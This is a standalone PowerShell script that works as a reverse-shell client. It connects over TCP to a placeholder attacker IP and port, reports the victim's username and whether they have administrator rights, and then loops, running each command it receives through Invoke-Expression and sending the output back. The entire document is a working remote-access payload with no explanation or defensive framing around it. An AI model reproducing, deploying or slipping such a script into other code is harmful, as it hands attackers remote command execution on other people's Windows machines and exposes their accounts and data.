$socket = New-Object System.Net.Sockets.TcpClient('INPUT_IP_HERE', INPUT_PORT_HERE)
$stream = $socket.GetStream()

function Send-Msg($data) {
    $bytes = [System.Text.Encoding]::UTF8.GetBytes([string]$data + "`0")
    $stream.Write($bytes, 0, $bytes.Length)
}

function Recv-Msg {
    $sb = [System.Text.StringBuilder]::new()
    $buffer = New-Object byte[] 4096
    do {
        $count = $stream.Read($buffer, 0, $buffer.Length)
        [void]$sb.Append([System.Text.Encoding]::UTF8.GetString($buffer, 0, $count))
    } while (-not $sb.ToString().Contains("`0"))
    return $sb.ToString().Replace("`0", "")
}

Send-Msg([System.Environment]::UserName)
Start-Sleep -Seconds 1
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if ($isAdmin) { Send-Msg('1') } else { Send-Msg('0') }
Start-Sleep -Seconds 1
Send-Msg('powershell')

while ($true) {
    $cmd = Recv-Msg
    if ($cmd -eq 'exit') { break }
    elseif ($cmd -eq 'background' -or $cmd -eq 'bg') { continue }
    elseif ($cmd.StartsWith('cd ')) {
        $dir = $cmd.Substring(3).Trim()
        try { Set-Location $dir } catch {}
        Send-Msg((Get-Location).Path)
    } else {
        try {
            $out = Invoke-Expression $cmd 2>&1 | Out-String
            Send-Msg($out)
        } catch {
            Send-Msg($_.Exception.Message)
        }
    }
}
$socket.Close()
